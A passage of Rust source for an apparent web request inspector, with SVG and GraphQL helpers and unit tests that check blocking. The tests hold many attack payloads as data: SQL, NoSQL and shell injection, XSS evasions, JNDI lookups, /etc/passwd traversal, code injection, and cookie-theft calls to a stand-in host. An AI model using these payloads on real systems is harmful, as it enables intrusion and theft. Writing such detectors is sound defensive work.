/// event handler (`on…=`), an attribute of [`LOADING_ATTRIBUTES`] (but an `href` to a
/// fragment, `#icon`), a CSS `url(` other than
/// a reference inside the document (`url(#clip)`), another CSS function that loads
/// (`image-set(`…), a backslash that could be a CSS escape, `expression(`, `@import`, a
/// behaviour binding or a script URI. Such markup runs and loads nothing wherever it is
/// reflected:
/// as page content it draws; after a quote breaks out of an attribute, what follows is
/// shapes, which HTML outside SVG reads as unknown, inert elements; served as an image or
/// a file it is a picture.
fn inert_svg_drawing(v: &str) -> bool {
    let b = v.as_bytes();
    let mut svg = false;
    for (i, _) in v.match_indices('<') {
        // `< svg`, `</ svg>` as the tag indicators read them
        let rest = v[i + 1..].trim_start();
        let rest = rest.strip_prefix('/').map_or(rest, str::trim_start);
        if !rest.starts_with(|c: char| c.is_ascii_alphabetic()) {
            continue; // `<!--`, `<![cdata[`, `<?xml`, `< 3`
        }
        let len = rest
            .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':' | '.')))
            .unwrap_or(rest.len());
        let name = &rest[..len];
        if !SVG_DRAWING.contains(&name) {
            return false;
        }
        svg |= name == "svg";
    }
    if !svg {
        return false;
    }
    // `name` as an attribute: not glued to a longer name before it, `=` after it; an
    // `href` (`xlink:href`) to a fragment of the same document loads nothing
    let attribute = |name: &str| {
        v.match_indices(name).any(|(i, _)| {
            let glued =
                i > 0 && (b[i - 1].is_ascii_alphanumeric() || matches!(b[i - 1], b'-' | b'_'));
            let value = v[i + name.len()..].trim_start().strip_prefix('=');
            !glued && value.is_some_and(|a| name != "href" || markup::outside_reference(a))
        })
    };
    let handler = v.match_indices("on").any(|(i, _)| {
        let glued = i > 0 && b[i - 1].is_ascii_alphanumeric();
        let rest = &v[i + 2..];
        let len = rest.len()
            - rest
                .trim_start_matches(|c: char| c.is_ascii_alphabetic())
                .len();
        !glued && len > 0 && rest[len..].trim_start().starts_with('=')
    });
    let outside_url = v.match_indices("url(").any(|(i, _)| {
        !v[i + 4..]
            .trim_start()
            .trim_start_matches(['"', '\''])
            .starts_with('#')
    });
    // a backslash other than JSON's `\"` and `\/` could be a CSS escape (`\75 rl(` is
    // `url(`)
    let css_escape = v
        .match_indices('\\')
        .any(|(i, _)| !v[i + 1..].starts_with(['"', '/']));
    !handler
        && !outside_url
        && !css_escape
        && !LOADING_ATTRIBUTES.iter().any(|a| attribute(a))
        && ![
            "image-set(",
            "image(",
            "cross-fade(",
            "src(",
            "expression(",
            "@import",
            "behavior",
            "-moz-binding",
            "javascript:",
            "vbscript:",
            "livescript:",
        ]
        .iter()
        .any(|p| v.contains(p))
}

/// Whether `v` (decoded, lower-cased) is a GraphQL operation in which every `$where` is a
/// variable: declared with a type in the operation's variable list
/// (`query offers($id: ID!, $where: OfferFilter) {`) or passed as an argument after it
/// (`offers(where: $where)`). Mongo's `$where` is an object key with JavaScript after it
/// (`{"$where": "…"}`, `{$where: function…}`, `x[$where]=`), which neither of those is.
fn graphql_where_variables(v: &str) -> bool {
    let word = |c: char| c.is_ascii_alphanumeric() || c == '_';
    let t = v.trim_start();
    let Some(rest) = ["query", "mutation", "subscription"]
        .iter()
        .find_map(|k| t.strip_prefix(k))
        .filter(|r| r.starts_with(|c: char| c.is_whitespace() || c == '('))
    else {
        return false;
    };
    // the variable list: `(` after the operation's name, up to the first `)`
    let Some(open) = rest.find('(') else {
        return false;
    };
    if !rest[..open].trim().chars().all(word) {
        return false;
    }
    let list_start = v.len() - rest.len() + open;
    let Some(list_end) = v[list_start..].find(')').map(|n| list_start + n) else {
        return false;
    };
    let mut variable = false;
    for (i, _) in v.match_indices("$where") {
        let after = &v[i + "$where".len()..];
        if after.starts_with(word) {
            continue; // another name (`$whereabouts`)
        }
        let before = v[..i].trim_end();
        let declared =
            i < list_end && before.ends_with(['(', ',', '!', ']']) && graphql_type_then_end(after);
        let passed = i > list_end
            && before.ends_with(':')
            && after.trim_start().starts_with([',', ')', '}']);
        if !declared && !passed {
            return false;
        }
        variable = true;
    }
    variable
}

/// `: Type`, `: [Type!]!` and what may follow a variable's type: `,` `)`, a default value
/// (`=`), a directive (`@`) or the next variable (`$`).
fn graphql_type_then_end(s: &str) -> bool {
    let Some(t) = s.trim_start().strip_prefix(':') else {
        return false;
    };
    let mut t = t.trim_start();
    let mut lists = 0;
    while let Some(r) = t.strip_prefix('[') {
        lists += 1;
        t = r.trim_start();
    }
    if !t.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_') {
        return false;
    }
    t = t
        .trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_')
        .trim_start();
    t = t.strip_prefix('!').unwrap_or(t).trim_start();
    for _ in 0..lists {
        let Some(r) = t.strip_prefix(']') else {
            return false;
        };
        t = r.trim_start();
        t = t.strip_prefix('!').unwrap_or(t).trim_start();
    }
    t.starts_with([',', ')', '=', '@', '$'])
}

fn floor_char(s: &str, mut i: usize) -> usize {
    while !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

fn form_pairs(s: &str) -> impl Iterator<Item = (&str, &str)> {
    s.split('&')
        .filter(|p| !p.is_empty())
        .map(|p| p.split_once('=').unwrap_or((p, "")))
}

fn decode_name(k: &str) -> String {
    let d = percent_decode(k, true);
    truncate(&d, 64).to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn exclusions_leave_out_indicators_not_values() {
        let w = Inspector::new();
        let body = b"content=%3Cscript%3Ealert(1)%3C%2Fscript%3E+1%27+OR+%271%27%3D%271&title=%3Cscript%3Ealert(2)%3C%2Fscript%3E";
        let req = HttpRequest {
            path_and_query: "/wp-admin/post.php",
            headers: &[],
            content_type: Some("application/x-www-form-urlencoded"),
            body,
        };
        let plain = w.inspect_with(&req, w.limits());
        let at = |r: &Inspection, loc: &str| {
            r.findings
                .iter()
                .filter(|f| f.location == loc)
                .map(|f| (f.class, f.score))
                .collect::<Vec<_>>()
        };
        assert!(plain.findings.iter().any(|f| f.location == "body:content"));
        assert!(plain.excluded.is_empty());
        // XSS left out in `content` only: its SQL injection still counts, `title` is untouched
        let xss = Exclusion {
            locations: vec!["body:content".into()],
            classes: vec![AttackClass::CrossSiteScripting],
            ..Exclusion::default()
        };
        let unrelated = Exclusion {
            locations: vec!["query:nothing".into()],
            ..Exclusion::default()
        };
        let r = w.inspect_excluding(&req, w.limits(), &[&unrelated, &xss], None);
        let content = at(&r, "body:content");
        assert_eq!(content.len(), 1, "{:?}", r.findings);
        assert_eq!(content[0].0, AttackClass::SqlInjection);
        assert_eq!(at(&r, "body:title"), at(&plain, "body:title"));
        assert_eq!(
            r.excluded,
            vec![1],
            "only the exclusion that left something out"
        );
        // every indicator in `content`: nothing found there
        let all = Exclusion {
            locations: vec!["args:content".into()],
            ..Exclusion::default()
        };
        let r = w.inspect_excluding(&req, w.limits(), &[&all], None);
        assert!(at(&r, "body:content").is_empty());
        assert!(!at(&r, "body:title").is_empty());
        // by indicator name, observed values see the reduced score
        let named = Exclusion {
            indicators: vec!["script_tag".into()],
            locations: vec!["body:title".into()],
            ..Exclusion::default()
        };
        let mut tops = Vec::new();
        let r = w.inspect_excluding(
            &req,
            w.limits(),
            &[&named],
            Some(&mut |v: &ValueView<'_>| {
                if v.location == "body:title" {
                    tops.push(v.top.map(|t| t.1));
                }
            }),
        );
        let title = at(&r, "body:title");
        let before = at(&plain, "body:title");
        assert!(
            title.is_empty() || title[0].1 < before[0].1,
            "{title:?} vs {before:?}"
        );
        assert_eq!(tops.len(), 1);
    }

    /// Byte offsets of `s`'s windows: (start, end) of each.
    fn window_spans(s: &str) -> Vec<(usize, usize)> {
        windows(s)
            .iter()
            .map(|w| {
                let start = w.as_ptr() as usize - s.as_ptr() as usize;
                (start, start + w.len())
            })
            .collect()
    }

    /// Checks that the windows of `s` cover every byte, and that neighbours share at
    /// least `OVERLAP` bytes (and not much more).
    fn assert_windows_overlap(s: &str) {
        let spans = window_spans(s);
        assert!(spans.len() > 1);
        assert_eq!(spans[0].0, 0);
        assert_eq!(spans.last().unwrap().1, s.len());
        for (a, b) in spans.iter().zip(&spans[1..]) {
            assert!(b.1 - b.0 <= WINDOW && b.1 > b.0);
            assert!(b.0 > a.0, "no progress");
            let shared = a.1.saturating_sub(b.0);
            assert!(
                (OVERLAP..=OVERLAP + WORD_SLACK + 6).contains(&shared),
                "windows {a:?} and {b:?} share {shared} bytes"
            );
        }
    }

    #[test]
    fn windows_cover_every_byte_with_overlap() {
        let ascii = "word ".repeat(10_000);
        let dense = "x".repeat(50_000);
        let multibyte = "Grüße, 日本語のテキスト。".repeat(2_000);
        for s in [ascii.as_str(), dense.as_str(), multibyte.as_str()] {
            assert_windows_overlap(s);
        }
        assert_eq!(windows("short"), vec!["short"]);
    }

    /// The overlap used to shrink to 0 bytes when the only whitespace near a boundary was
    /// the last byte of a window (`admin' --` with its space at byte 8191 was in neither
    /// window whole). Whitespace at every offset around the boundary keeps the overlap at
    /// `OVERLAP` bytes or more, and a payload of up to `OVERLAP` bytes at every offset
    /// around it is whole in a window.
    #[test]
    fn overlap_has_a_lower_bound_wherever_the_whitespace_is() {
        let boundary = WINDOW;
        let worst = boundary - OVERLAP - WORD_SLACK - 8..boundary + 8;
        for ws in worst.clone() {
            for c in [" ", "\t", "\u{3000}"] {
                let mut s = "a".repeat(3 * WINDOW);
                s.replace_range(ws..ws + 1, c);
                assert_windows_overlap(&s);
            }
        }
        // several whitespaces, one of them at the end of the first window
        let mut s = "a".repeat(3 * WINDOW);
        for ws in [
            boundary - 1,
            boundary - OVERLAP + 1,
            boundary - OVERLAP - WORD_SLACK,
        ] {
            s.replace_range(ws..ws + 1, " ");
        }
        assert_windows_overlap(&s);
        for len in [9, OVERLAP] {
            for at in boundary - OVERLAP - 16..boundary + 16 {
                let mut s = "a".repeat(3 * WINDOW);
                s.replace_range(at..at + len, &"b".repeat(len));
                // the payload's own whitespace where the old search would have cut
                s.replace_range(at + 1..at + 2, " ");
                let whole = window_spans(&s)
                    .iter()
                    .any(|&(start, end)| start <= at && at + len <= end);
                assert!(whole, "a {len}-byte payload at {at} is split");
            }
        }
    }

    /// Many large text files cost what one file costs: they share one budget of
    /// `max_file_len`, and running out of it is not flagged.
    #[test]
    fn text_files_share_one_budget() {
        use std::fmt::Write as _;
        let w = Inspector::new();
        let file = "word ".repeat(20_000);
        let mut body = String::new();
        for i in 0..20 {
            let _ = write!(
                body,
                "--XyZ\r\nContent-Disposition: form-data; name=\"f{i}\"; filename=\"f{i}.txt\"\r\n\
                 Content-Type: text/plain\r\n\r\n{file}\r\n"
            );
        }
        body.push_str("--XyZ--\r\n");
        let scan = Scan::new(w.limits());
        let found = w
            .inspect_multipart(&scan, body.as_bytes(), "XyZ", &mut Vec::new())
            .unwrap();
        assert!(found.is_empty(), "{found:?}");
        assert_eq!(scan.file_bytes.get(), w.max_file_len);
        assert!(scan.oversize_body.get().is_none());
        // 2 names per file and ~10 windows for the 64 KiB inspected (not ~200 windows)
        assert!(scan.values.get() < 64, "{} values", scan.values.get());
        // a smaller budget is kept to as well, and the parameters' budget isn't the files'
        for (limits, inspected) in [
            (w.limits().with_max_file_len(4096), 4096),
            (w.limits().with_max_body_len(4096), w.max_file_len),
        ] {
            let scan = Scan::new(limits);
            w.inspect_multipart(&scan, body.as_bytes(), "XyZ", &mut Vec::new());
            assert_eq!(scan.file_bytes.get(), inspected);
        }
    }

    #[test]
    fn both_indicator_engines_find_the_same_matches() {
        let w = Inspector::new();
        let mut x: u64 = 42;
        let mut random = |len: usize| -> String {
            (0..len)
                .map(|_| {
                    x ^= x << 13;
                    x ^= x >> 7;
                    x ^= x << 17;
                    (b' ' + (x % 95) as u8) as char
                })
                .collect::<String>()
                .to_lowercase()
        };
        let mut values: Vec<String> = [
            "1' union select username,password from users--",
            "<img src=x onerror=alert(1)>",
            "${jndi:ldap://evil.example/a}",
            "../../../../etc/passwd",
            ";cat /etc/passwd",
            "{{7*7}}",
            "{\"$where\": \"sleep(100)\"}",
            "<?php system($_get['c']); ?>",
            "the quick brown fox jumps over the lazy dog",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        values.extend((0..20).map(|i| random(64 + i * 97)));
        for v in &values {
            for jndi_only in [false, true] {
                let mut set = w.indicator_matches(v, false, jndi_only);
                if jndi_only {
                    set.retain(|&i| w.jndi_only[i]);
                }
                assert_eq!(set, w.indicator_matches(v, true, jndi_only), "{v:?}");
            }
        }
    }

    #[test]
    fn the_observer_sees_every_value_with_its_score() {
        let w = Inspector::new();
        let headers = vec![("User-Agent".to_string(), "Mozilla/5.0".to_string())];
        let req = HttpRequest {
            path_and_query: "/p?q=Blue+Jacket&id=1%20OR%201%3D1&n=a%2F*b*%2F",
            headers: &headers,
            content_type: Some("application/json"),
            body: br#"{"a": "same", "b": "same", "c": "<script>alert(1)</script>"}"#,
        };
        let mut seen: Vec<(String, String, Option<f64>)> = Vec::new();
        let observed = w.inspect_observed(&req, w.limits(), &mut |v| {
            seen.push((
                v.location.to_string(),
                v.normalised.to_string(),
                v.top.map(|t| t.1),
            ))
        });
        let plain = w.inspect(&req);
        let key = |i: &Inspection| {
            i.findings
                .iter()
                .map(|f| (f.location.clone(), f.score))
                .collect::<Vec<_>>()
        };
        assert_eq!(key(&observed), key(&plain), "observing changes nothing");
        let get = |loc: &str| seen.iter().find(|s| s.0 == loc).cloned();
        assert_eq!(
            get("query:q"),
            Some(("query:q".into(), "blue jacket".into(), None))
        );
        assert!(get("query:id").unwrap().2.unwrap() >= 7.0);
        // below `min_score` (no finding), the score is still reported
        let weak = get("query:n").unwrap().2.unwrap();
        assert!(weak > 0.0 && weak < w.min_score, "{weak}");
        assert!(plain.findings.iter().all(|f| f.location != "query:n"));
        assert!(get("path").is_some() && get("header:user-agent").is_some());
        assert!(get("json.c").unwrap().2.unwrap() >= 7.0);
        // a JSON string inspected clean once is not repeated
        assert_eq!(seen.iter().filter(|s| s.1 == "same").count(), 1);
    }

    #[test]
    fn too_many_values_are_flagged_not_skipped_silently() {
        let w = Inspector::new();
        let mut query = String::new();
        for i in 0..MAX_VALUES {
            use std::fmt::Write as _;
            let _ = write!(query, "a{i}=1&");
        }
        let target = format!("/?{query}x=%3Cscript%3Ealert(1)%3C%2Fscript%3E");
        let r = w.inspect(&HttpRequest {
            path_and_query: &target,
            headers: &[],
            content_type: None,
            body: b"",
        });
        let limit = r
            .findings
            .iter()
            .find(|f| f.indicators == ["inspection_limit"]);
        assert_eq!(limit.map(|f| f.score), Some(7.0));
        // under the limit nothing is flagged
        let r = w.inspect(&HttpRequest {
            path_and_query: "/?a=1&b=2",
            headers: &[],
            content_type: None,
            body: b"",
        });
        assert!(r.findings.is_empty());
    }

    #[test]
    fn multibyte_shell_argument_does_not_panic() {
        // used to slice a `&str` inside 'é' (`a[1..2]`) and panic the connection's task
        let w = Inspector::new();
        for v in [";cat -é", "a;id -ü", "x|cat -€"] {
            let _ = w.inspect_value("query:x", v, true);
        }
        let headers = vec![("user-agent".to_string(), "Mozilla;cat -é".to_string())];
        let _ = w.inspect(&HttpRequest {
            path_and_query: "/search?q=%3Bcat%20-%C3%A9",
            headers: &headers,
            content_type: None,
            body: b"",
        });
    }

    #[test]
    fn locations_and_body_types() {
        let w = Inspector::new();
        let headers = vec![
            ("User-Agent".to_string(), "Mozilla/5.0".to_string()),
            (
                "X-Api-Version".to_string(),
                "${jndi:ldap://x/a}".to_string(),
            ),
            (
                "Cookie".to_string(),
                "sid=abc; pref=%27%20OR%20%271%27%3D%271".to_string(),
            ),
        ];
        let body = br#"{"user": {"name": "<script>alert(1)</script>", "$where": "1"}}"#;
        let r = w.inspect(&HttpRequest {
            path_and_query: "/search?q=shoes&id=1%20UNION%20SELECT%201,2--",
            headers: &headers,
            content_type: Some("application/json"),
            body,
        });
        let locs: Vec<(&str, &str)> = r
            .findings
            .iter()
            .filter(|f| f.score >= 7.0)
            .map(|f| (f.location.as_str(), f.class.as_str()))
            .collect();
        assert!(locs.contains(&("query:id", "sql_injection")), "{locs:?}");
        assert!(
            locs.contains(&("header:x-api-version", "jndi_injection")),
            "{locs:?}"
        );
        assert!(locs.contains(&("cookie:pref", "sql_injection")), "{locs:?}");
        assert!(locs.contains(&("json.user.name", "xss")), "{locs:?}");
        assert!(
            locs.contains(&("json.user-key", "nosql_injection")),
            "{locs:?}"
        );
        assert!(!locs.iter().any(|(l, _)| *l == "query:q"));
    }

    #[test]
    fn xml_attribute_values_and_text_are_values() {
        let w = Inspector::new();
        let xml = |ct: &str, body: &str| {
            w.inspect(&HttpRequest {
                path_and_query: "/api",
                headers: &[],
                content_type: Some(ct),
                body: body.as_bytes(),
            })
        };
        // a payload that is an attribute's or an element's whole value: in the document it
        // starts in the middle of markup, where no breakout is found
        for (ct, body, location) in [
            (
                "application/xml",
                r#"<?xml version="1.0"?><root><a probe="1' or '1'='1"></a></root>"#,
                "body:probe",
            ),
            (
                "text/xml",
                "<root><cmd>;cat /etc/passwd</cmd></root>",
                "body:cmd",
            ),
            (
                "application/soap+xml",
                "<e><q><![CDATA[1) or (1=1]]></q></e>",
                "body:q",
            ),
            (
                "text/plain",
                "<?xml version=\"1.0\"?><a b=\"x&#39; union select 1,2--\"/>",
                "body:b",
            ),
        ] {
            let r = xml(ct, body);
            let top = r.top().expect("a finding");
            assert!(top.score >= 7.0, "{body}: {:?}", r.findings);
            assert_eq!(top.location, location, "{body}");
        }
        // ordinary documents stay below the block score, value by value
        for body in [
            r#"<?xml version="1.0"?><methodCall><methodName>wp.getPosts</methodName><params><param><value><string>admin</string></value></param><param><value><string>post</string></value></param></params></methodCall>"#,
            r#"<?xml version="1.0"?><order><customer name="O'Neil &amp; Sons"/><line sku="A-100" qty="2">Blue widget, 10% off</line><notes>Leave at the door; ring twice &amp; wait. Don't knock -- the dog barks.</notes></order>"#,
            r#"<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"><url><loc>https://www.example.com/products?id=3&amp;sort=desc</loc></url></urlset>"#,
        ] {
            let r = xml("application/xml", body);
            assert!(r.max_score() < 7.0, "{body}: {:?}", r.findings);
        }
    }

    #[test]
    fn server_side_code_injection_classes() {
        let w = Inspector::new();
        for (v, class) in [
            (
                "_$$ND_FUNC$$_function(){require('child_process').exec('id')}()",
                "code_injection",
            ),
            (
                "#{require.main.constructor._load('child_process').spawn('id')}",
                "code_injection",
            ),
            (
                "this.constructor.constructor('return process')()",
                "code_injection",
            ),
            ("while(!false){}", "code_injection"),
            ("@{[system 'whoami']}", "code_injection"),
            (
                "{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\"}",
                "code_injection",
            ),
            ("__proto__[isAdmin]", "prototype_pollution"),
            ("x.constructor.prototype.polluted", "prototype_pollution"),
            (
                "#set($c=$x.class.forName('a'+'b'))#set($m=$c.getMethod('ex'+'ec'))",
                "template_injection",
            ),
        ] {
            let f = w.inspect_value("query:x", v, false).expect(v);
            assert!(f.score >= 7.0, "{v}: {f:?}");
            assert_eq!(f.class.as_str(), class, "{v}: {f:?}");
        }
    }

    #[test]
    fn xss_evasions_are_blocked() {
        let w = Inspector::new();
        for v in [
            "＜script＞alert(1)＜/script＞",
            "\u{bc}script\u{be}alert(1)\u{bc}/script\u{be}",
            "ja&tab;vascript:alert(1)",
            "\"onzoom=alert(1)",
            "window[\"alert\"](window[\"document\"][\"cookie\"])",
            "[].sort.call`${alert}1337`",
            "!![]+[]",
            "<x:script xmlns:x=\"http://www.w3.org/1999/xhtml\">alert(1)</x:script>",
            "<p style=\"background:url(javascript:alert(1))\">",
        ] {
            let f = w.inspect_value("query:q", v, false).expect(v);
            assert!(f.score >= 7.0, "{v}: {f:?}");
        }
        assert!(
            w.inspect_value("path", "/javascript-manual/document.cookie", false)
                .is_none_or(|f| f.score < 7.0)
        );
    }

    /// A GraphQL variable called `$where` is not Mongo's `$where`; the operator as a key,
    /// also next to such a document or inside one of its strings, still blocks.
    #[test]
    fn graphql_where_variables_are_not_mongo_where() {
        let w = Inspector::new();
        let run = |body: &str| {
            w.inspect(&HttpRequest {
                path_and_query: "/graphql?operationName=MemberOffers",
                headers: &[],
                content_type: Some("application/json"),
                body: body.as_bytes(),
            })
            .max_score()
        };
        // a made-up operation of the recorded shape
        let query = "query MemberOffers($memberId: MemberId!, $where: MemberOffersInput) {\n  member(memberId: $memberId) {\n    id\n    offers(where: $where) {\n      ...OfferFields\n      __typename\n    }\n  }\n}";
        for q in [
            query.to_string(),
            query.replace("MemberOffersInput", "MemberOffersInput!"),
            query.replace("$where: MemberOffersInput", "$where: OfferFilter = {}"),
            "query Rewards($where: RewardsInput) { rewards(where: $where) { id } }".to_string(),
        ] {
            let body = serde_json::json!({
                "operationName": "MemberOffers",
                "variables": {"memberId": "m-1", "where": {"status": "ACTIVE"}},
                "query": q,
            });
            assert!(run(&body.to_string()) < 7.0, "{q}");
        }
        for body in [
            // the operator in the variables, in a string of the document, after it
            serde_json::json!({"query": query, "variables": {"where": {"$where": "sleep(5000)"}}}),
            serde_json::json!({"query": "query { users(filter: \"{\\\"$where\\\": \\\"sleep(100)\\\"}\") { id } }"}),
            serde_json::json!({"query": format!("{query} {{$where: function() {{ return true }}}}")}),
            serde_json::json!({"query": "query q($where: X) { a(where: $where) } , $where: sleep(5000)"}),
            serde_json::json!({"filter": "', $where: '1 == 1"}),
        ] {
            assert!(run(&body.to_string()) >= 7.0, "{body}");
        }
        assert!(graphql_where_variables(&query.to_lowercase()));
        for v in [
            "{$where: function() { return true }}",
            "query q { a(where: \"$where\") }",
            "query q($where: sleep(5000)) { a }",
            "query q($a: Int) { b(c: [$where]) }",
        ] {
            assert!(!graphql_where_variables(v), "{v}");
        }
    }

    /// `javascript:void(0)` runs nothing: analytics record it as the clicked link (an
    /// Adobe-style click-map cookie, a tracked link URL). Any script beyond it still blocks.
    #[test]
    fn inert_script_uris_pass_and_script_after_them_blocks() {
        let w = Inspector::new();
        let score =
            |location: &str, v: &str| w.inspect_value(location, v, true).map_or(0.0, |f| f.score);
        // made-up values of the recorded shapes: the click-map cookie nests its link in
        // encoded parameters, the tracker sends the link as a query value
        let click_map = "shop%3D%2526c.%2526a.%2526activitymap.%2526page%253Dhome%2526link%253DMenu%2526region%253Dnav%2526.activitymap%2526.a%2526.c%2526pid%253Dhome%2526oid%253Djavascript%25253Avoid(0)%25253B%2526oidt%253D2%2526ot%253DA";
        for (location, v) in [
            ("cookie:s_x", click_map),
            ("cookie:s_x", &click_map.replace("%25253B", "")),
            (
                "cookie:s_x",
                &click_map.replace("%25253B", "%25253B%25257D"),
            ),
            ("query:link_url", "javascript:void(0)"),
            ("query:link_url", "javascript:void(0);"),
            ("query:link_url", "javascript: void 0"),
            ("query:link_url", "JavaScript:Void(0)"),
            ("query:dest", "javascript:void(0)&ot=A&pe=lnk_o"),
            ("query:link_url", "javascript:;"),
        ] {
            assert!(score(location, v) < 7.0, "{location}: {v}");
        }
        // the end of an HTML attribute right after `void(0)`
        assert!(inert_script_uris("<a href=\"javascript:void(0)\">"));
        assert!(inert_script_uris("<a href='javascript:void(0)'>"));
        assert!(!inert_script_uris("javascript:void(0);'<b>'"));
        assert!(!inert_script_uris("javascript:void(0) 'x'"));
        assert!(!inert_script_uris("javascript:void(0)&x=>alert(1)"));
        // the quote that opened the URI closes it after `;`; a string literal in `void()`
        assert!(inert_script_uris("{\"d\":\"javascript:void(0);\",\"x\":1}"));
        assert!(inert_script_uris("<a href='javascript:void(0);'>"));
        assert!(inert_script_uris("javascript:void('0');"));
        assert!(!inert_script_uris("\"javascript:void(0);\"+import('//x')"));
        assert!(!inert_script_uris("'javascript:void(0);\""));
        assert!(!inert_script_uris("javascript:void(0);\"x\""));
        assert!(!inert_script_uris("javascript:void('0'+x());"));
        assert!(!inert_script_uris("javascript:void('\\');x()//');"));
        for v in [
            "javascript:void(0);alert(1)",
            "javascript:void(alert(1))",
            "javascript:void(0)&alert(1)",
            "javascript:void(0)||alert(document.domain)",
            "javascript:void(0),alert(1)",
            "javascript:void(0)%0aalert(1)",
            "javascript:void(0)/**/;alert(1)",
            "javascript:void(0)&x==alert(1)",
            "javascript:void(0);(alert(1))",
            "javascript:void(0);[alert(1)]",
            "javascript:void 0;fetch('//evil.example/'+document.cookie)",
            "javascript:alert(1)",
            "pid=home&oid=javascript:void(0)&ot=A&u=javascript:alert(1)",
            "vbscript:msgbox(1)",
        ] {
            assert!(score("query:link_url", v) >= 7.0, "{v}");
            assert!(score("cookie:s_x", v) >= 7.0, "{v}");
        }
    }

    /// A script URI's script is code wherever its call stands: after a comment and a line
    /// break, after a statement, behind operators, parentheses or a keyword; an assignment
    /// runs too. A script that is empty, a comment or `void(0)`, and prose that names the
    /// language, run nothing.
    #[test]
    fn script_uris_with_code_anywhere_in_their_script_block() {
        let w = Inspector::new();
        let score =
            |location: &str, v: &str| w.inspect_value(location, v, true).map_or(0.0, |f| f.score);
        for v in [
            "javascript://%0aalert(1)",
            "javascript://x.example/%0d%0aprint()",
            "javascript:1;alert(1)",
            "javascript:0,alert(1)",
            "javascript:!alert(1)",
            "javascript:void alert(1)",
            "javascript:typeof alert(1)",
            "javascript:{alert(1)}",
            "javascript:(alert)(1)",
            "javascript:(()=>alert(1))()",
            "javascript:alert?.(1)",
            "javascript:await import('//evil.example/x.js')",
            "javascript:location=name",
            "javascript:location.href='//evil.example'",
            "javascript:a=alert;a(1)",
        ] {
            assert!(score("query:url", v) >= 7.0, "{v}");
            assert!(score("cookie:s_x", v) >= 7.0, "{v}");
        }
        for v in [
            "javascript://",
            "javascript:// see the docs",
            "javascript:",
            // `a=:` is a syntax error: nothing runs
            "{ \"javascript:a=:,\":\"foo\" }",
            "pid=home&oid=javascript:;&ot=A&oidt=1",
            "pid=home&oid=javascript:void(0)&ot=A&x=f(1)",
            "In JavaScript: x = 5 assigns five",
            "JavaScript: (the language) is fun",
            "Skills: JavaScript: 5 years, Python: 3 years",
            "Learn JavaScript: new features in ES2024",
        ] {
            assert!(score("query:q", v) < 7.0, "{v}");
        }
    }

    /// Shapes, text, gradients, clips: inert. Anything that runs, loads, links, animates or
    /// could hide a CSS function in an escape: not.
    #[test]
    fn inert_svg_drawing_is_shapes_alone() {
        for v in [
            "<svg xmlns=\"http://www.w3.org/2000/svg\"><path d=\"m0 0h9\"/></svg>",
            "data:image/svg+xml,<svg viewbox=\"0 0 9 9\"><g><rect width=\"9\"/><text>a</text></g></svg>",
            "<svg><defs><clippath id=\"c\"><rect/></clippath></defs><path clip-path=\"url(#c)\" d=\"m0\"/></svg>",
            "{\"icon\":\"<svg xmlns=\\\"http://www.w3.org/2000/svg\\\"><path d=\\\"m0\\\"/><\\/svg>\"}",
            "<?xml version=\"1.0\"?><svg><polygon points=\"0,0 9,0 4,9\"/></svg>",
            // an icon sprite: a copy of an element of the same document
            "<svg><use href=\"#a\"/></svg>",
            "<svg class=\"i\"><use xlink:href='#i-check'></use></svg>",
            "<svg><symbol id=\"a\"><path d=\"m0\"/></symbol></svg>",
        ] {
            assert!(inert_svg_drawing(v), "{v}");
        }
        for v in [
            "<path d=\"m0\"/>",
            "<svg><path/></svg><img src=x>",
            "<svg><image href=\"//x.example/a.png\"/></svg>",
            "<svg><use href=\"//x.example/s.svg#a\"/></svg>",
            "<svg><use xlink:href=\"data:image/svg+xml,<svg id='a'>…</svg>#a\"/></svg>",
            "<svg><use href=#a href=/s.svg#a /></svg>",
            "<svg><path xlink:href=\"//x.example/\"/></svg>",
            "<svg/onload=x()>",
            "<svg><path d=\"m0\" data-x=\"1\" onclick=\"x()\"/></svg>",
            "<svg><path d=\"m0\" style=\"fill:url(http://x.example/#a)\"/></svg>",
            "<svg><rect style=\"background:image-set('//x.example/a' 1x)\"/></svg>",
            "<svg><rect fill=\"\\75 rl(//x.example/a#b)\"/></svg>",
            "<svg><!-- <script>x()</script> --></svg>",
            "<svg><desc><![cdata[</desc><b>x</b>]]></desc></svg>",
            "<svg><text>javascript:x()</text></svg>",
            "<svg><animate attributename=\"fill\" to=\"red\"/></svg>",
        ] {
            assert!(!inert_svg_drawing(v), "{v}");
        }
    }

    /// An inline SVG sprite (`<use xlink:href="#icon">`) refers to an element of the same
    /// document: no XSS and no SQL comment, in a form post, JSON or a query. The same
    /// attributes with a script URI, a `data:` document or another host still block.
    #[test]
    fn svg_sprite_references_pass_and_references_elsewhere_block() {
        let w = Inspector::new();
        let score = |location: &str, v: &str| {
            w.inspect_value(location, v, location.starts_with("query"))
                .map_or(0.0, |f| f.score)
        };
        for location in ["body:comment", "json.html", "query:q"] {
            for v in [
                "<svg><use xlink:href=\"#icon\"/></svg>",
                "<svg class=\"i\" aria-hidden=\"true\"><use xlink:href=\"#i-check\"></use></svg> Save",
                "<svg><use href='#cart'></use></svg>",
            ] {
                assert!(score(location, v) < 7.0, "{location}: {v}");
            }
            for v in [
                "<svg><a xlink:href=\"javascript:alert(1)\"><text y=\"9\">x</text></a></svg>",
                "<svg><use xlink:href=\"data:image/svg+xml;base64,PHN2ZyBpZD0ieCI+PC9zdmc+#x\"/></svg>",
                "x\" xlink:href=\"javascript:alert(1)",
                "\"><svg><use xlink:href=\"//evil.example/x.svg#a\"/></svg>",
                "<svg><animate xlink:href=\"#a\" attributename=\"href\" values=\"javascript:alert(1)\"/></svg>",
            ] {
                assert!(score(location, v) >= 7.0, "{location}: {v}");
            }
        }
    }

    #[test]
    fn session_fixation_needs_missing_or_foreign_referer() {
        let w = Inspector::new();
        let run = |referer: Option<&str>| {
            let mut headers = vec![("Host".to_string(), "shop.example.com".to_string())];
            if let Some(r) = referer {
                headers.push(("Referer".to_string(), r.to_string()));
            }
            w.inspect(&HttpRequest {
                path_and_query: "/login.php?JSESSIONID=74B0CB414BD77D17",
                headers: &headers,
                content_type: None,
